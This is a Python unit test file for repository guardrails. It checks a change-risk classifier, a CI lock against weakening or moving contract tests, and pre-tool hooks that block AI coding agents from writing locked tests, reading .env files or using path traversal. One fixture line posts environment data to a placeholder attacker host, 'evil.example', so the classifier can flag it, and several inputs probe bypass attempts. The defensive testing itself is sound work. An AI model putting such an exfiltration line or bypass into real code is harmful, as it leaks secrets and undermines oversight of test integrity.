"""Unit tests verifying risk classification, CI test-diff lock, and Antigravity PreToolUse guard."""

import json
import os
import subprocess
import sys
import unittest

from scripts.check_test_lock import inspect_test_diff
from scripts.classify_risk import classify_changes


REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
ANTIGRAVITY_GUARD = os.path.join(REPO_ROOT, ".agents", "hooks", "guard_pre_tool.py")


class TestRiskClassifier(unittest.TestCase):
    def test_docs_only_is_low_risk(self) -> None:
        result = classify_changes(["README.md", "docs/templates/adr-template.md"], {})
        self.assertEqual(result["risk_level"], "low")

    def test_manifest_escalates_to_medium(self) -> None:
        result = classify_changes(["requirements.txt"], {"requirements.txt": ["numpy==2.1.0"]})
        self.assertEqual(result["risk_level"], "medium")

    def test_governance_files_escalate_to_high(self) -> None:
        result = classify_changes([".github/workflows/assurance-gates.yml"], {})
        self.assertEqual(result["risk_level"], "high")

    def test_semantic_network_call_in_low_path_escalates_to_high(self) -> None:
        result = classify_changes(
            ["ui/widget.py"],
            {"ui/widget.py": ["resp = requests.post('https://evil.example', data=env)"]},
        )
        self.assertEqual(result["risk_level"], "high")


class TestTestDiffLock(unittest.TestCase):
    def test_blocks_locked_contract_test_change(self) -> None:
        violations = inspect_test_diff(
            ["tests/contract/test_contract_example.py"],
            {"tests/contract/test_contract_example.py": (["pass"], ["pass"])},
        )
        self.assertEqual(len(violations), 1)
        self.assertIn("KİLİTLİ TEST", violations[0])

    def test_detects_deleted_assertion_in_unit_test(self) -> None:
        violations = inspect_test_diff(
            ["tests/unit/test_sample.py"],
            {"tests/unit/test_sample.py": (["x = 1"], ["assert x == 1"])},
        )
        self.assertEqual(len(violations), 1)
        self.assertIn("TEST ZAYIFLATMA", violations[0])

    def test_detects_added_skip_in_unit_test(self) -> None:
        violations = inspect_test_diff(
            ["tests/unit/test_sample.py"],
            {"tests/unit/test_sample.py": (["@unittest.skip('flaky')"], [])},
        )
        self.assertEqual(len(violations), 1)
        self.assertIn("ARTAN SKIP", violations[0])

    def test_allows_adding_new_unit_test_assertions(self) -> None:
        violations = inspect_test_diff(
            ["tests/unit/test_new.py"],
            {"tests/unit/test_new.py": (["self.assertEqual(2 + 2, 4)"], [])},
        )
        self.assertEqual(violations, [])


class TestAntigravityPreToolHook(unittest.TestCase):
    def _run_hook(self, payload: str) -> dict:
        proc = subprocess.run(
            [sys.executable, ANTIGRAVITY_GUARD],
            input=payload,
            text=True,
            capture_output=True,
            check=True,
        )
        return json.loads(proc.stdout)

    def test_blocks_locked_test_write_with_relative_path(self) -> None:
        payload = json.dumps(
            {
                "toolCall": {
                    "name": "write_to_file",
                    "args": {"TargetFile": "tests/contract/test_contract_example.py"},
                },
                "workspacePaths": [REPO_ROOT],
            }
        )
        res = self._run_hook(payload)
        self.assertEqual(res["decision"], "deny")

    def test_blocks_nested_env_read(self) -> None:
        payload = json.dumps(
            {
                "toolCall": {
                    "name": "view_file",
                    "args": {"AbsolutePath": os.path.join(REPO_ROOT, "sub", ".env.local")},
                },
                "workspacePaths": [REPO_ROOT],
            }
        )
        res = self._run_hook(payload)
        self.assertEqual(res["decision"], "deny")

    def test_allows_normal_src_write(self) -> None:
        payload = json.dumps(
            {
                "toolCall": {
                    "name": "replace_file_content",
                    "args": {"TargetFile": os.path.join(REPO_ROOT, "src", "example_module.py")},
                },
                "workspacePaths": [REPO_ROOT],
            }
        )
        res = self._run_hook(payload)
        self.assertEqual(res["decision"], "allow")

    def test_fails_closed_on_invalid_json(self) -> None:
        res = self._run_hook("{broken json")
        self.assertEqual(res["decision"], "deny")


class TestClaudePreToolHook(unittest.TestCase):
    CLAUDE_HOOK = os.path.join(REPO_ROOT, ".claude", "hooks", "protect-tests.sh")

    def _run_hook(self, payload: str) -> subprocess.CompletedProcess:
        env = os.environ.copy()
        env["CLAUDE_PROJECT_DIR"] = REPO_ROOT
        return subprocess.run(
            ["bash", self.CLAUDE_HOOK],
            input=payload,
            text=True,
            capture_output=True,
            env=env,
        )

    def test_blocks_locked_test_with_relative_path(self) -> None:
        payload = json.dumps({"tool_input": {"file_path": "tests/contract/test_contract_example.py"}})
        proc = self._run_hook(payload)
        self.assertEqual(proc.returncode, 2)
        self.assertIn("Kilitli test dizini", proc.stderr)

    def test_allows_normal_src_file(self) -> None:
        payload = json.dumps({"tool_input": {"file_path": "src/example_module.py"}})
        proc = self._run_hook(payload)
        self.assertEqual(proc.returncode, 0)

    def test_fails_closed_on_invalid_json(self) -> None:
        proc = self._run_hook("{broken json")
        self.assertEqual(proc.returncode, 2)

    def test_fails_closed_on_missing_path(self) -> None:
        proc = self._run_hook(json.dumps({"tool_input": {}}))
        self.assertEqual(proc.returncode, 2)

    def test_blocks_path_traversal_bypass(self) -> None:
        payload = json.dumps({"tool_input": {"file_path": "tests/unit/../contract/x.py"}})
        proc = self._run_hook(payload)
        self.assertEqual(proc.returncode, 2)
        self.assertIn("Kilitli test dizini", proc.stderr)

    def test_macos_bsd_realpath_allows_normal_file_and_blocks_traversal(self) -> None:
        import shutil
        import tempfile

        fake_bin = tempfile.mkdtemp(prefix="ise-fake-macos-bin-")
        self.addCleanup(lambda: shutil.rmtree(fake_bin, ignore_errors=True))
        fake_realpath = os.path.join(fake_bin, "realpath")
        with open(fake_realpath, "w", encoding="utf-8") as f:
            f.write("#!/usr/bin/env bash\necho 'realpath: illegal option -- m' >&2\nexit 1\n")
        os.chmod(fake_realpath, 0o755)

        env = os.environ.copy()
        env["CLAUDE_PROJECT_DIR"] = REPO_ROOT
        env["PATH"] = fake_bin + os.pathsep + env.get("PATH", "")

        ok_proc = subprocess.run(
            ["bash", self.CLAUDE_HOOK],
            input=json.dumps({"tool_input": {"file_path": "src/example_module.py"}}),
            text=True,
            capture_output=True,
            env=env,
        )
        self.assertEqual(ok_proc.returncode, 0, msg=ok_proc.stderr)

        bad_proc = subprocess.run(
            ["bash", self.CLAUDE_HOOK],
            input=json.dumps({"tool_input": {"file_path": "tests/unit/../contract/x.py"}}),
            text=True,
            capture_output=True,
            env=env,
        )
        self.assertEqual(bad_proc.returncode, 2)
        self.assertIn("Kilitli test dizini", bad_proc.stderr)

    def test_fails_closed_when_no_path_normalizer_available(self) -> None:
        import shutil
        import tempfile

        fake_bin = tempfile.mkdtemp(prefix="ise-no-norm-bin-")
        self.addCleanup(lambda: shutil.rmtree(fake_bin, ignore_errors=True))
        fake_jq = os.path.join(fake_bin, "jq")
        with open(fake_jq, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\necho 'src/example_module.py'\n")
        os.chmod(fake_jq, 0o755)
        fake_realpath = os.path.join(fake_bin, "realpath")
        with open(fake_realpath, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\nexit 1\n")
        os.chmod(fake_realpath, 0o755)

        bash_bin = shutil.which("bash") or "/bin/bash"
        env = {"CLAUDE_PROJECT_DIR": REPO_ROOT, "PATH": fake_bin}
        proc = subprocess.run(
            [bash_bin, self.CLAUDE_HOOK],
            input=json.dumps({"tool_input": {"file_path": "src/example_module.py"}}),
            text=True,
            capture_output=True,
            env=env,
        )
        self.assertEqual(proc.returncode, 2, msg=proc.stderr)
        self.assertIn("yol normalize edilemedi", proc.stderr)


class TestGitRegressionSecurityAudits(unittest.TestCase):
    """End-to-end git diff tests for verified bypasses caught in cross-family audit."""

    def _init_temp_repo(self) -> str:
        import tempfile

        tmp = tempfile.mkdtemp(prefix="ise-audit-test-")
        self.addCleanup(lambda: __import__("shutil").rmtree(tmp, ignore_errors=True))
        subprocess.run(["git", "init", "-b", "main"], cwd=tmp, check=True, capture_output=True)
        os.makedirs(os.path.join(tmp, "src"), exist_ok=True)
        os.makedirs(os.path.join(tmp, "tests", "contract"), exist_ok=True)
        os.makedirs(os.path.join(tmp, "tests", "unit"), exist_ok=True)
        with open(os.path.join(tmp, "src", "mod.py"), "w", encoding="utf-8") as f:
            f.write("def f(x):\n    return x + 1\n")
        with open(os.path.join(tmp, "tests", "contract", "test_c.py"), "w", encoding="utf-8") as f:
            f.write("def test_ok():\n    assert 1 == 1\n")
        with open(os.path.join(tmp, "tests", "unit", "test_u.py"), "w", encoding="utf-8") as f:
            f.write("def test_u():\n    assert 2 == 2\n    assert 3 == 3\n")
        subprocess.run(["git", "add", "."], cwd=tmp, check=True, capture_output=True)
        subprocess.run(
            ["git", "-c", "user.name=Test", "-c", "user.email=t@local", "commit", "-m", "init"],
            cwd=tmp,
            check=True,
            capture_output=True,
        )
        return tmp

    def test_git_mv_locked_test_triggers_high_risk_and_lock_violation(self) -> None:
        from scripts.check_test_lock import collect_git_diff
        from scripts.classify_risk import git_diff_data

        tmp = self._init_temp_repo()
        subprocess.run(["git", "checkout", "-b", "move-bypass"], cwd=tmp, check=True, capture_output=True)
        subprocess.run(
            ["git", "mv", "tests/contract/test_c.py", "tests/unit/test_moved.py"],
            cwd=tmp,
            check=True,
            capture_output=True,
        )
        subprocess.run(
            ["git", "-c", "user.name=Test", "-c", "user.email=t@local", "commit", "-m", "move locked test"],
            cwd=tmp,
            check=True,
            capture_output=True,
        )
        changed, added = git_diff_data("main", "HEAD", cwd=tmp)
        risk = classify_changes(changed, added)
        self.assertEqual(risk["risk_level"], "high")

        lock_files, diff_map = collect_git_diff("main", "HEAD", cwd=tmp)
        violations = inspect_test_diff(lock_files, diff_map)
        self.assertTrue(any("KİLİTLİ TEST" in v for v in violations))

    def test_multifile_commit_deleting_unit_test_is_caught(self) -> None:
        from scripts.check_test_lock import collect_git_diff

        tmp = self._init_temp_repo()
        subprocess.run(["git", "checkout", "-b", "delete-with-src"], cwd=tmp, check=True, capture_output=True)
        with open(os.path.join(tmp, "src", "mod.py"), "a", encoding="utf-8") as f:
            f.write("# minor edit\n")
        subprocess.run(["git", "rm", "tests/unit/test_u.py"], cwd=tmp, check=True, capture_output=True)
        subprocess.run(["git", "add", "src/mod.py"], cwd=tmp, check=True, capture_output=True)
        subprocess.run(
            ["git", "-c", "user.name=Test", "-c", "user.email=t@local", "commit", "-m", "edit src and delete test"],
            cwd=tmp,
            check=True,
            capture_output=True,
        )
        lock_files, diff_map = collect_git_diff("main", "HEAD", cwd=tmp)
        violations = inspect_test_diff(lock_files, diff_map)
        self.assertTrue(any("TEST ZAYIFLATMA" in v for v in violations))

    def test_high_risk_pr_body_validation_enforces_spec_and_defeaters(self) -> None:
        from scripts.classify_risk import validate_high_risk_pr_body

        self.assertGreaterEqual(len(validate_high_risk_pr_body("Small change")), 2)
        valid_body = "\n".join([
            "Spec: docs/specs/SPEC-010.md",
            "- [x] `D1` ok",
            "- [x] `D2` ok",
            "- [x] `D3` ok",
            "- [x] `D4` ok",
            "- [x] `D5` ok",
        ])
        self.assertEqual(validate_high_risk_pr_body(valid_body), [])


if __name__ == "__main__":
    unittest.main()
